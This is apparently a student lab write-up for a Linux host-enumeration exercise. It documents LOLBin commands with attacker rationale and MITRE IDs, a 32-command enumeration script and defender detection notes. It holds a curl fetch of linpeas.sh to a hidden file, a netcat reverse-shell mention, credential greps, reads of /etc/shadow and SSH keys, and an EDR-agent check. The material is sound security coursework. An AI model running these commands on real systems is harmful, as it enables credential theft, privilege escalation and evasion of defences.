| A4 | `grep -rniI "password" /etc /home /var/www 2>/dev/null` | Finds secrets in config/source files | Harvests stored credentials for escalation and lateral movement | T1552.001 |
| A5 | `strings -n 8 <file>` | Readable text inside binaries/dumps/files | Recovers secrets, paths, and config from non-text files | T1005 |

### A1. curl

**Command and flags:**

```
curl -s http://192.168.3.x/linpeas.sh -o /tmp/.le && chmod +x /tmp/.le
```

| Flag | Meaning |
| --- | --- |
| `-s` | Silent — suppresses the progress meter so the activity is quieter |
| `-o <file>` | Writes the response to a file instead of stdout |

**What information it gathers:** Retrieves arbitrary remote content — enumeration scripts, exploit binaries — or, in reverse (`curl -T`/`--data`), sends local files to an attacker-controlled server.

**Why an attacker wants it:** `curl` is preinstalled and trusted, so pulling in post-exploitation tooling or exfiltrating data through it blends into normal traffic and avoids dropping a flagged downloader. It is the Linux analogue of the Windows `certutil`/`Invoke-WebRequest` download pattern.

**Reference:** GTFOBins / man page | **MITRE ATT&CK:** T1105 (Ingress Tool Transfer)

*(paste screenshot of your output here)*

### A2. nc (netcat)

**Command and flags:**

```
nc -nv 192.168.3.x 4444
```

| Flag | Meaning |
| --- | --- |
| `-n` | No DNS resolution (faster, quieter) |
| `-v` | Verbose — confirms connection state |

**What information it gathers:** Establishes arbitrary TCP/UDP channels: banner-grabbing services, transferring files, or binding/reverse shells (`nc -e /bin/bash`, or a mkfifo pipe on builds without `-e`).

**Why an attacker wants it:** Netcat turns the shell into a full network client/server with one preinstalled binary — the backbone of reverse shells and manual data transfer when no C2 framework is present.

**Reference:** GTFOBins / man page | **MITRE ATT&CK:** T1095 (Non-Application Layer Protocol)

*(paste screenshot of your output here)*

### A3. tcpdump

**Command and flags:**

```
sudo tcpdump -i any -c 100 -w /tmp/cap.pcap
```

| Flag | Meaning |
| --- | --- |
| `-i any` | Capture on all interfaces |
| `-c 100` | Stop after 100 packets |
| `-w <file>` | Write raw packets to a pcap for offline analysis |

**What information it gathers:** Captures packets crossing the host's interfaces, including cleartext protocols (HTTP, FTP, Telnet, SNMP) that may carry usernames, passwords, and session tokens.

**Why an attacker wants it:** Passive sniffing harvests credentials and internal traffic patterns without touching the targets directly, which is extremely quiet. Requires root/`CAP_NET_RAW`, so it pairs with a successful escalation.

**Reference:** man page / MITRE | **MITRE ATT&CK:** T1040 (Network Sniffing)

*(paste screenshot of your output here)*

### A4. grep (recursive credential hunt)

**Command and flags:**

```
grep -rniI "password\|passwd\|secret\|api_key\|token" /etc /home /var/www 2>/dev/null
```

| Flag | Meaning |
| --- | --- |
| `-r` | Recurse into directories |
| `-n` | Show line numbers (locates the exact hit) |
| `-i` | Case-insensitive |
| `-I` | Skip binary files (reduces noise) |

**What information it gathers:** Finds hard-coded credentials and secrets scattered through config files, web-app source, and dotfiles.

**Why an attacker wants it:** Developers and admins routinely leave cleartext passwords and API keys in config and source. A single recursive grep surfaces reusable credentials for privilege escalation and lateral movement far faster than manual review.

**Reference:** GTFOBins / man page | **MITRE ATT&CK:** T1552.001 (Unsecured Credentials: Credentials In Files)

*(paste screenshot of your output here)*

### A5. strings

**Command and flags:**

```
strings -n 8 /path/to/binary_or_dump
```

| Flag | Meaning |
| --- | --- |
| `-n 8` | Only sequences of 8+ printable chars (filters noise) |

**What information it gathers:** Extracts human-readable text embedded in non-text files — compiled binaries, core dumps, memory images, cache files — revealing paths, URLs, config values, and sometimes hard-coded secrets.

**Why an attacker wants it:** Secrets and useful metadata often hide inside binaries and dumps that aren't greppable as plain text. `strings` pulls them out with a preinstalled coreutils binary, no special tooling needed.

**Reference:** man page / MITRE | **MITRE ATT&CK:** T1005 (Data from Local System)

*(paste screenshot of your output here)*

---

## Enumeration Script

**Script file:** `enumerate.sh`

A single runnable bash script with all 32 commands, each redirecting to its own file in `/tmp/enumeration/`. Runs end to end as the standard user; `sudo -n` is used where elevation helps so a missing password **notes the failure instead of hanging**.

```bash
#!/bin/bash
# SEC-335 Week 9 - Linux Host Enumeration
# Author: RGBeann   Date: 2026-10-24
# Usage: ./enumerate.sh   (run as standard user; sudo -n commands note failure instead of hanging)

OUT=/tmp/enumeration
mkdir -p "$OUT"

# 1. Current user, groups, and privileges
id > "$OUT/01_user_groups_privs.txt" 2>&1

# 2. Running processes
ps aux > "$OUT/02_processes.txt" 2>&1

# 3. Open network sockets and connections
ss -tulpn > "$OUT/03_sockets.txt" 2>&1

# 4. Running services
systemctl list-units --type=service --state=running > "$OUT/04_services.txt" 2>&1

# 5. All local user accounts
cat /etc/passwd > "$OUT/05_users.txt" 2>&1

# 6. All local groups
cat /etc/group > "$OUT/06_groups.txt" 2>&1

# 7. Users in the sudo (administrators) group
getent group sudo > "$OUT/07_sudo_group.txt" 2>&1

# 8. Network configuration (IP, gateway, DNS)
{ ip a; echo; ip route; echo; cat /etc/resolv.conf; } > "$OUT/08_network_config.txt" 2>&1

# 9. Firewall policies (needs root)
sudo -n iptables -L -n -v > "$OUT/09_firewall.txt" 2>&1 || \
  sudo -n nft list ruleset >> "$OUT/09_firewall.txt" 2>&1 || \
  echo "firewall rules require sudo (no cached credential)" >> "$OUT/09_firewall.txt"

# 10. ARP table
ip neigh > "$OUT/10_arp.txt" 2>&1

# 11. SMB sessions (needs samba + root)
sudo -n smbstatus > "$OUT/11_smb_sessions.txt" 2>&1 || \
  echo "smbstatus unavailable (not installed or needs sudo)" > "$OUT/11_smb_sessions.txt"

# 12. System information
{ uname -a; echo; cat /etc/os-release; } > "$OUT/12_system_info.txt" 2>&1

# 13. Sudo privileges for the current account, including NOPASSWD entries
sudo -n -l > "$OUT/13_sudo_privs.txt" 2>&1 || \
  echo "sudo -l requires a password (no cached credential)" > "$OUT/13_sudo_privs.txt"

# 14. Logged-in users, active sessions, and login history
{ who; echo; w; echo; last -a | head -n 25; } > "$OUT/14_logins.txt" 2>&1

# 15. Shell command history left behind by local users
{ cat ~/.bash_history; echo; cat ~/.zsh_history 2>/dev/null; } > "$OUT/15_shell_history.txt" 2>&1

# 16. Environment variables of the current shell and running processes
{ env; echo; tr '\0' '\n' < /proc/self/environ; } > "$OUT/16_environment.txt" 2>&1

# 17. SUID and SGID binaries on the filesystem
find / -type f \( -perm -4000 -o -perm -2000 \) -exec ls -la {} \; 2>/dev/null > "$OUT/17_suid_sgid.txt" 2>&1

# 18. File capabilities assigned to installed binaries
getcap -r / 2>/dev/null > "$OUT/18_capabilities.txt" 2>&1

# 19. Scheduled tasks: cron jobs and systemd timers
{ cat /etc/crontab; echo; ls -la /etc/cron.*; echo; crontab -l 2>/dev/null; echo; systemctl list-timers --all; } > "$OUT/19_scheduled_tasks.txt" 2>&1

# 20. Installed security tools and EDR agents, and whether they are running
{ ps aux | grep -Ei 'falcon|crowdstrike|carbonblack|cbagent|sentinel|osquery|wazuh|ossec|clamav|auditd|snort|suricata' | grep -v grep; echo; systemctl list-units --type=service | grep -Ei 'falcon|crowd|carbon|wazuh|ossec|clam|audit|edr'; echo; which clamscan auditctl osqueryi 2>/dev/null; } > "$OUT/20_security_tools.txt" 2>&1

# 21. Installed software package inventory
{ dpkg -l 2>/dev/null || rpm -qa 2>/dev/null; } > "$OUT/21_packages.txt" 2>&1

# 22. Kernel version and build information
{ uname -r; echo; uname -a; echo; cat /proc/version; } > "$OUT/22_kernel.txt" 2>&1

# 23. Mounted filesystems and free disk space
{ mount; echo; df -h; echo; cat /etc/fstab; } > "$OUT/23_mounts_disk.txt" 2>&1

# 24. SSH keys, authorized_keys files, and SSH client/server configuration
{ ls -la ~/.ssh 2>/dev/null; echo; cat ~/.ssh/authorized_keys 2>/dev/null; echo; cat ~/.ssh/known_hosts 2>/dev/null; echo; grep -vE '^\s*#|^\s*$' /etc/ssh/sshd_config 2>/dev/null; } > "$OUT/24_ssh.txt" 2>&1

# 25. Password hash store - permissions and readability
{ ls -l /etc/shadow /etc/passwd; echo; cat /etc/shadow 2>&1 | head; } > "$OUT/25_shadow_perms.txt" 2>&1

# 26. Authentication events and failed login attempts in system logs (needs root)
sudo -n sh -c 'tail -n 50 /var/log/auth.log 2>/dev/null || tail -n 50 /var/log/secure 2>/dev/null; echo; lastb | head -n 25' > "$OUT/26_auth_logs.txt" 2>&1 || \
  echo "auth logs require sudo (no cached credential)" > "$OUT/26_auth_logs.txt"

# 27. Running containers and container runtime socket permissions
{ docker ps 2>&1; echo; ls -la /var/run/docker.sock 2>&1; echo; id | grep -o docker; } > "$OUT/27_containers.txt" 2>&1

# 28. SELinux or AppArmor status
{ sestatus 2>/dev/null; getenforce 2>/dev/null; echo; aa-status 2>/dev/null || cat /sys/kernel/security/apparmor/profiles 2>/dev/null; } > "$OUT/28_mac_status.txt" 2>&1

# 29. Exported NFS / network file shares
{ cat /etc/exports 2>/dev/null; echo; showmount -e localhost 2>/dev/null; echo; showmount -e 2>/dev/null; } > "$OUT/29_nfs_exports.txt" 2>&1

# 30. Hostname, FQDN, and configured domain membership
{ hostnamectl; echo; hostname -f; echo; cat /etc/hostname; echo; domainname; echo; cat /etc/hosts; } > "$OUT/30_hostname_domain.txt" 2>&1

# 31. World-writable files and directories in system locations
{ find / -xdev -type d -perm -0002 2>/dev/null; echo '--- files ---'; find / -xdev -type f -perm -0002 2>/dev/null; } > "$OUT/31_world_writable.txt" 2>&1

# 32. Files opened by running processes, including deleted-but-still-open files
{ lsof +L1 2>/dev/null; echo '--- sample open files ---'; lsof -nP 2>/dev/null | head -n 40; } > "$OUT/32_open_files.txt" 2>&1

echo "Enumeration complete: $(ls -1 "$OUT" | wc -l) files in $OUT"
```

**Run and verify**

```
chmod +x enumerate.sh
rm -f /tmp/enumeration/*.txt     # prove the script regenerates everything
./enumerate.sh
ls -1 /tmp/enumeration | wc -l   # expect 32
find /tmp/enumeration -type f -empty   # expect no output (no empty files)
```

*(screenshot: script run - 32 files regenerated, none empty)*

---

## Compression

Compress all output files into one archive with each tool, and verify extraction.

### Archive with tar + gzip

```
tar -czvf enumeration.tar.gz -C /tmp enumeration
```

*(paste screenshot of tar creating the archive)*

### Archive with zip

```
zip -r enumeration.zip /tmp/enumeration
```

*(paste screenshot of zip creating the archive)*

### Verify the archives

```
ls -lh enumeration.tar.gz enumeration.zip
mkdir -p /tmp/extract_test && tar -xzvf enumeration.tar.gz -C /tmp/extract_test
diff -r /tmp/enumeration /tmp/extract_test/enumeration && echo "archive verified"
```

*(paste screenshot of archive listing and successful extraction)*

*(Optional 7z: `7z a enumeration.7z /tmp/enumeration` — include a screenshot if you use it.)*

**Archive link:** *(link to `enumeration.tar.gz` / `enumeration.zip` in the repo)*

---

## Tech Journal Submission Checklist

- [ ] (1) Output files for all 32 enumeration commands (non-empty, consistent naming), linked via GitHub: *(link)*
- [ ] (2) 5 additional LOLBin commands documented (command + flags, info gathered, why an attacker wants it)
- [ ] (3) Screenshots showing each compression tool creating its archive
- [ ] (4) Script containing each of the 32 commands redirecting output to a file: *(link)*
- [ ] Every command documented with: exact command, my own screenshot, attacker-focused paragraph citing fields from my output, MITRE ATT&CK ID
- [ ] Commands that required sudo (9, 11, 26) and any substituted tools (ss, ip, nft) noted

---

## Questions / Reflection

**1. Why do attackers prefer Living Off the Land binaries over uploading custom enumeration tools?**

LOLBins are already present and trusted on every Linux host, so running `id`, `ps`, `ss`, or `find` looks identical to normal administration and does not trigger antivirus or EDR the way a dropped binary would. Uploading a custom tool creates a file on disk that can be hashed, signed as malicious, flagged by file-integrity monitoring, or caught leaving the network. Living off the land avoids all of that: no new executable, no download artifact, and activity that blends into the baseline. The shell itself (`bash`/`sh`) is the primary LOLBin — it reads files, redirects output, and chains commands without writing anything new to disk.

**2. Which three commands gave the most valuable information for privilege escalation on your host, and why?**

*(Answer from your actual results. Strong candidates and why: `sudo -l` (#13) — shows exactly what you can run as root, and a single NOPASSWD entry is often an immediate GTFOBins breakout; `find` for SUID/SGID (#17) — a non-standard root-owned SUID binary is a direct escalation; `id`/group membership (#1, #6) — `docker`, `lxd`, or `disk` membership is effectively root. Name the three that actually paid off on your VM and cite the specific values.)*

**3. Which commands required sudo, and what does that tell you about what a low-privileged attacker can and cannot see?**

On this host the firewall rules (#9), SMB sessions (#11), and auth logs (#26) required `sudo`, and full `/etc/shadow` contents (#25) and cross-user `lsof` (#32) are root-gated as well. This shows that a low-privileged attacker can map the host extensively — users, groups, processes, sockets, SUID binaries, SSH material, scheduled tasks — purely with unprivileged reads, which is why enumeration is so productive even before escalation. What stays hidden is the data that directly enables the *next* big step: password hashes, other users' open files and secrets, and the full defensive picture (firewall/log contents). The attacker's job is therefore to use the freely readable information to find the one escalation path that unlocks the root-gated data.

**4. What could a defender log or alert on (auditd, process creation events, bash history) to detect this enumeration?**

A defender can enable `auditd` with rules watching reads of sensitive files (`/etc/shadow`, `/etc/sudoers`, SSH keys) and execution of discovery binaries, giving process-creation events with the full command line, user, and parent process — the Linux equivalent of Sysmon Event ID 1. The tell is not any single command but the *pattern*: one process running `id`, `ps`, `ss`, `sudo -l`, a filesystem-wide SUID `find`, and `getcap -r /` back-to-back in seconds is classic automated enumeration (e.g. LinPEAS). Bash history, shipped to a central log, and alerts on mass filesystem scans or `find ... -perm -4000` across `/` are high-signal. Centralizing logs off-host matters too, since an attacker who escalates will try to wipe `auth.log` and history locally.

---

## Sources

- MITRE ATT&CK - T1033, T1082, T1087.001, T1049, T1016, T1018, T1057, T1007, T1069.001, T1548.001, T1548.003, T1552.001, T1552.003, T1552.004, T1053.003, T1053.006, T1518, T1518.001, T1003.008, T1613, T1135, T1083, T1105, T1095, T1040, T1005
- GTFOBins - https://gtfobins.github.io/
- Man pages consulted: `id`, `ps`, `ss`, `ip`, `find`, `getcap`, `lsof`, `systemctl`, `tar`, `gzip`, `zip`
- Other references: *(list any additional sources you used)*

> Formatted with Claude